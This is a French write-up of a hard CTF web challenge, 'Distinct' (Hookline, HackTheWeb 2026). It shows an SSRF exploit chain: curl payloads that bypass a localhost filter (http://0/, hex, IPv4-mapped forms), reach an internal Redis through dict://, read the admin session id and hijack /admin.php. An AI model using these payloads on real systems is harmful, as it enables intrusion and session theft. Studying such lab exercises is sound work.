---
title: "Distinct (Hookline) — SSRF, dict:// vers Redis et vol de session"
category: "Web"
difficulty: "Hard"
ctf: "HackTheWeb 2026"
competition: hacktheweb-2026
date: 2026-12-05
points: 500
tags:
  - ssrf
  - redis
  - filter-bypass
  - session-hijack
  - webverselabs
summary: "Un inspecteur de webhooks expose une SSRF au filtre anti-localhost incomplet ; le schéma dict:// atteint un Redis interne non authentifié, d'où le vol du sid de l'administrateur."
lang: fr
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters) — write-up individuel, joué sous le pseudo **r0r0**. Flags volontairement masqués (`WEBVERSE{REDACTED}`).*

## Briefing

> Hookline is a webhook inspector. Point it at an endpoint and it **sends a server-side request** so you can see exactly what that endpoint returns, headers and body.

Description = **SSRF** explicite, avec réponse complète renvoyée. Le défi est « hard » : il y a un filtre anti-SSRF à contourner.

## Recon

- Stack : **PHP 8.2**, cookie de session `sid=guest_...`.
- Le front (`/static/app.js`) poste vers **`/fetch.php`** un JSON `{url}` ; la réponse est `{ ok, status, bytes, body }`.
- Il existe **`/admin.php`** : « This console is restricted to the workspace owner's session. »

## Exploitation

### 1. Contourner le filtre SSRF

Les représentations classiques de localhost sont bloquées (`127.0.0.1`, `localhost`, `::1`, `127.1`, `2130706433`, `0.0.0.0`). Le filtre résout et compare l'IP aux plages privées, mais rate certaines **formes « distinctes »** de l'adresse (d'où le nom du challenge) :

```
http://0/            -> 0.0.0.0 => 127.0.0.1
http://0x7f000001/   -> hex de 127.0.0.1
http://[::ffff:127.0.0.1]/   -> IPv4-mapped IPv6
```

```bash
curl -s -X POST "$BASE/fetch.php" -H 'Content-Type: application/json' \
  --data-raw '{"url":"http://0/admin.php"}'
# ok=True status=200  => on atteint admin.php en local
```

Mais `admin.php` reste gardé par **session**, pas par IP : atteindre localhost ne suffit pas.

### 2. Pivot vers les services internes

```
file://   -> bloqué
gopher:// -> bloqué
dict://   -> AUTORISÉ
```

`dict://` permet d'envoyer des commandes à un service TCP interne :

```bash
--data-raw '{"url":"dict://0:6379/info"}'
# => redis_version:8.0.2  — un Redis tourne sur 127.0.0.1:6379
```

### 3. SSRF Redis : voler la session owner

Les sessions sont stockées dans Redis. On énumère via `dict://` :

```bash
r(){ curl -s -X POST "$BASE/fetch.php" -H 'Content-Type: application/json' \
       --data-raw "{\"url\":\"dict://0:6379/$1\"}"; }

r "keys:*"           # => "adminsession"
r "get:adminsession" # => "adm_f2...e" (sid du workspace owner)
```

### 4. Session hijack

`admin.php` compare simplement le cookie `sid` à la valeur `adminsession`. Il suffit de présenter ce sid :

```bash
curl -s -b "sid=adm_f2...e" "$BASE/admin.php"
```

```
Workspace administration — Signed in as the workspace owner.
Root signing key:
WEBVERSE{REDACTED}
```

## Récapitulatif

**Chaîne :** SSRF sur `/fetch.php` → bypass du filtre localhost (`http://0/`, hex, IPv4-mapped) → schéma `dict://` autorisé → Redis interne non authentifié → `GET adminsession` donne le sid owner → cookie `sid` rejoué sur `/admin.php` → flag.
